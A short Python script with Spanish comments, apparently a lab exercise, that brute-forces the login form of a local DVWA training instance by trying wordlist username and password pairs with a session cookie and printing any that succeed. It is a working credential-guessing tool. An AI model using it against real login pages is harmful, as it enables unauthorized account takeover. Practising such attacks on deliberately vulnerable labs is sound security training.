import requests

# URL del formulario de DVWA
url = "http://localhost/vulnerabilities/brute/"

# Cookies necesarias para mantener la sesión activa en DVWA
cookies = {
    "PHPSESSID": "58f28as3le77qi8qi0d6n4c6h2",
    "security": "low"
}

# Encabezados para simular un navegador
headers = {
    "User-Agent": "Mozilla/5.0"
}

# Archivos con diccionario de usuarios y contraseñas
archivo_usuarios = "top-usernames-shortlist.txt"
archivo_contrasenas = "2024-197_most_used_passwords.txt"

# Leer usuarios y contraseñas desde los archivos
with open(archivo_usuarios, "r") as f:
    usuarios = [line.strip() for line in f.readlines()]

with open(archivo_contrasenas, "r") as f:
    contrasenas = [line.strip() for line in f.readlines()]

# Intentar combinaciones (ataque de fuerza bruta)
for usuario in usuarios:
    for contrasena in contrasenas:
        params = {
            "username": usuario,
            "password": contrasena,
            "Login": "Login"
        }

        response = requests.get(url, params=params, cookies=cookies, headers=headers)

        # Se imprimen las credenciales válidas
        if "Welcome" in response.text:
            print(f"[+] Credenciales válidas: {usuario}/{contrasena}")